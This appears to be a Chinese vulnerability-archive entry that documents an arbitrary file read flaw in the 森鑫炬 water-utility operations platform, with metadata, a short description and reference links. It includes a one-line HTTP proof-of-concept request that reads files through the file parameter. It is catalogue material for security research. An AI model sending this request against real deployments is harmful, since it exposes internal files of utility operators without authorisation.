---
title: 森鑫炬水务企业综合运营平台 /Forms/Instance/Get 文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: 森鑫炬水务企业综合运营平台
published: '2025-07-24'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9742.html
biupoc_url: https://poc.biu.life/ti/JvPKKlNv0g1O8eIZ5qrM7Dxhs1qUsfIM3_7INHtIqcr6TK6blaoV-lxZK_ljlRrCnfrtQtJeIQLBWUUuTLQ4inFTmNLxnqkRcuHFDXu_DZNPxUfLuYJRtfsiyE4GIbkHAWEDxayNiol5
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%A3%AE%E9%91%AB%E7%82%AC%E6%B0%B4%E5%8A%A1%E4%BC%81%E4%B8%9A%E7%BB%BC%E5%90%88%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0/%E6%A3%AE%E9%91%AB%E7%82%AC%E6%B0%B4%E5%8A%A1%E4%BC%81%E4%B8%9A%E7%BB%BC%E5%90%88%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0%20InstanceGet%20%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://ddpoc.com/DVB-2025-9742.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://nosec.org/m/share/5904.html
- https://cn-sec.com/archives/4298238.html
- https://ddpoc.com/DVB-2025-9582.html
- https://www.xtcaq.com/nd.jsp?id=9442
- https://cn-sec.com/archives/4298672.html
---

# 森鑫炬水务企业综合运营平台 /Forms/Instance/Get 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JvPKKlNv0g1O8eIZ5qrM7Dxhs1qUsfIM3_7INHtIqcr6TK6blaoV-lxZK_ljlRrCnfrtQtJeIQLBWUUuTLQ4inFTmNLxnqkRcuHFDXu_DZNPxUfLuYJRtfsiyE4GIbkHAWEDxayNiol5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：森鑫炬水务企业综合运营平台
- **收录日期**：2025-07-24
- **PoC 状态**：Public

## 描述

森鑫炬水务企业综合运营平台 /Forms/Instance/Get 存在任意文件读取漏洞,攻击者可获取系统内部敏感文件内容，造成信息泄露。

## PoC

```http
GET /Forms/Instance/Get?file=C://x HTTP/1.1
```

独立文件：[`pocs/2025/2025_森鑫炬水务企业综合运营平台-forms-instance-get-文件读取漏洞.http`](../../pocs/2025/2025_森鑫炬水务企业综合运营平台-forms-instance-get-文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9742.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%A3%AE%E9%91%AB%E7%82%AC%E6%B0%B4%E5%8A%A1%E4%BC%81%E4%B8%9A%E7%BB%BC%E5%90%88%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0/%E6%A3%AE%E9%91%AB%E7%82%AC%E6%B0%B4%E5%8A%A1%E4%BC%81%E4%B8%9A%E7%BB%BC%E5%90%88%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0%20InstanceGet%20%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://ddpoc.com/DVB-2025-9742.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://nosec.org/m/share/5904.html
- https://cn-sec.com/archives/4298238.html
- https://ddpoc.com/DVB-2025-9582.html
- https://www.xtcaq.com/nd.jsp?id=9442
- https://cn-sec.com/archives/4298672.html
